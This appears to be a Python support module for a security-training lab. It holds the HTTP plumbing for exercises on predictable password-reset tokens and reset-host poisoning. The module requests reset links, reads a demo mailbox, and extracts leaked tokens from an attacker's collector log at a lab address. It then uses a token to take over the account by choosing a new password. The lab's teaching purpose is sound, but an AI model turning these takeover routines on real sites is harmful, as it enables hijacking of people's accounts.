"""Plumbing for the reset-link tools: A07's predictable-reset-token (reset-recipe.py, reset-guess.py, reset-sandwich.py)
and A04's reset-host-poisoning (reset-loot.py).

The tools hold the lesson's idea (how the token is made, which values to try, where a caught link is); this module holds
the HTTP: asking the portal for a reset link, reading the links in Anna's own Fjordpost mailbox, reading the attacker's
own collector log, and trying a link. Lab addresses only: the portal at http://portal:3000, Fjordpost Mail at
http://10.68.0.15:8025 and the collector's log at http://10.68.0.20:8000/log.txt, never through a proxy. Any error ends
the tool with one line, never a stack trace.
"""

import hashlib
import http.cookiejar
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from email.utils import parsedate_to_datetime

PORTAL = "http://portal:3000/v/predictable-reset-token/%s/"
# Any reset lesson's mode, by variant and mode (A04's reset-host-poisoning); PORTAL above is A07's.
PORTAL_V = "http://portal:3000/v/%s/%s/"
MAIL = "http://10.68.0.15:8025/"
# The attacker's own collector: its log holds every /oob/ request, path and query included.
COLLECTOR_LOG = "http://10.68.0.20:8000/log.txt"
TIMEOUT = 10
MODES = ("vulnerable", "naive", "fixed")
CUSTOMER = re.compile(r"[a-z][a-z0-9.]{0,40}")
# Anna is the attacker and a customer: her own mailbox is the only one the tools can read.
MAILBOXES = {"anna.berg": ("anna.berg@nordvik.example", "lingon-sylt-12")}  # secret-scan:allow (a fake demo password, Fjordpost Mail's)
CHANGED = "Your password has been changed."


def _quit(kind, error, trace):
    sys.exit("%s: %s" % (sys.argv[0].rsplit("/", 1)[-1], error))


sys.excepthook = _quit


class _Stay(urllib.request.HTTPRedirectHandler):
    """A redirect is an answer to read, not a page to follow."""

    def redirect_request(self, *args):
        return None


def _browser():
    return urllib.request.build_opener(urllib.request.ProxyHandler({}), _Stay, urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))


def _open(browser, url, form=None):
    """(status, headers, body) of one request; a 3xx or 4xx is an answer too."""
    data = urllib.parse.urlencode(form).encode() if form is not None else None
    try:
        with browser.open(url, data, timeout=TIMEOUT) as res:
            return res.status, res.headers, res.read(1 << 20).decode("utf-8", "replace")
    except urllib.error.HTTPError as res:
        return res.code, res.headers, res.read(1 << 20).decode("utf-8", "replace")


def args(usage, extra=0):
    """The command line: <customer> <mode>, plus up to `extra` optional words; exits with the usage otherwise."""
    words = sys.argv[1:]
    if not 2 <= len(words) <= 2 + extra or not CUSTOMER.fullmatch(words[0]) or words[1] not in MODES:
        sys.exit("usage: " + usage)
    return words + [None] * (2 + extra - len(words))


def md5(text):
    return hashlib.md5(text.encode()).hexdigest()


def ask_reset(customer, mode):
    """Ask the portal to email `customer` a reset link; the second it answered (its Date header), as Unix seconds."""
    status, headers, _ = _open(_browser(), PORTAL % mode + "reset", {"customer": customer})
    if status >= 400:
        raise RuntimeError("the portal answered the reset form with %d" % status)
    return int(parsedate_to_datetime(headers["Date"]).timestamp())


def opens(mode, token):
    """Whether the reset link with `token` opens the page to choose a new password."""
    return "Choose a new password" in _open(_browser(), PORTAL % mode + "reset/choose?token=" + token)[2]


def take_over(mode, token, password, variant="predictable-reset-token"):
    """Choose `password` through the link; the portal's own answer when it changed, else a short refusal."""
    body = _open(_browser(), PORTAL_V % (variant, mode) + "reset/choose", {"token": token, "secret": password})[2]
    return CHANGED if CHANGED in body else "the portal did not change the password"


def collected_token(variant, mode):
    """The newest reset token the collector logged under /oob/<mode>/ for `variant`'s `mode` (a 64-hex strong token)."""
    log = _open(_browser(), COLLECTOR_LOG)[2]
    link = r" (?:GET|HEAD|POST) /oob/%s/v/%s/%s/reset/choose\?token=([0-9a-f]{64}) " % (re.escape(mode), re.escape(variant), re.escape(mode))
    found = re.findall(link, log)
    if not found:
        raise RuntimeError("no token for %s in the collector's log" % mode)
    return found[-1]


class Mailbox:
    """A customer's own Fjordpost mailbox, signed in; it remembers the links it already held."""

    def __init__(self, customer):
        if customer not in MAILBOXES:
            raise RuntimeError("only Anna's own mailbox can be read (anna.berg)")
        self.browser = _browser()
        address, secret = MAILBOXES[customer]
        status, _, _ = _open(self.browser, MAIL + "login", {"address": address, "secret": secret})
        if status != 303:
            raise RuntimeError("could not sign in to %s's mailbox" % customer)
        self.seen = set(self.tokens())

    def tokens(self, mode=None):
        """The tokens of the reset links in the inbox, newest first (of one mode, or every mode)."""
        page = _open(self.browser, MAIL)[2]
        which = re.escape(mode) if mode else "[a-z]+"
        found = re.findall(r"/v/predictable-reset-token/%s/reset/choose\?token=([0-9a-f]{32,64})" % which, page)
        return list(dict.fromkeys(found))

    def new_tokens(self, mode, count):
        """The `count` newest links of `mode` that arrived since sign-in, newest first (the mail follows the answer)."""
        for _ in range(30):
            new = [t for t in self.tokens(mode) if t not in self.seen]
            if len(new) >= count:
                return new[:count]
            time.sleep(0.2)
        raise RuntimeError("the reset mail did not arrive")
